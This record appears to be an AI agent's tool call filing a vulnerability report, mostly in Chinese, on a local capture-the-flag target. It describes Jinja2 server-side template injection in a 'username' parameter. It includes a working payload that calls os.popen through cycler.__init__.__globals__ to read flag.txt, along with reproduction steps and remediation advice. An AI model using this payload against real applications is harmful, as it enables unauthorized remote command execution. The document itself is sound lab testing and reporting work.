# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"cybersecurity-risk","directly_call_tool_params":{"evidence":"GET /?username={{7*7}} → 响应体 Welcome 49!；GET /?username={{ cycler.__init__.__globals__.os.popen('cat flag.txt').read() }} → 响应体 Welcome flag{e7f1e7e4-3abe-4643-9d9e-e64a767bca8b}!","parameter":"username (GET query)","payload":"{{ cycler.__init__.__globals__.os.popen('cat flag.txt').read() }}","reproduction":"GET http://127.0.0.1:32851/?username={{7*7}} 返回 Welcome 49!；再发送 GET /?username={{ cycler.__init__.__globals__.os.popen('cat flag.txt').read() }} 返回 flag 文件内容，证明任意命令执行。","severity":"critical","solution":"不要将用户输入作为模板字符串渲染；使用 render_template 传参而非 Template(input).render()；对输出做转义并禁用危险全局属性访问（如使用沙箱环境 SandboxedEnvironment）。","summary":"服务端将 username 查询参数直接作为 Jinja2 模板渲染，攻击者可通过 {{...}} 表达式执行任意 Python/系统命令。已验证通过 cycler.__init__.__globals__.os.popen('cat flag.txt').read() 读取 flag.txt 内容，实现未认证远程代码执行。","target":"http://127.0.0.1:32851/","title":"Jinja2 服务端模板注入导致远程代码执行 (SSTI RCE)","type":"rce"},"identifier":"report_ssti_rce"}
```

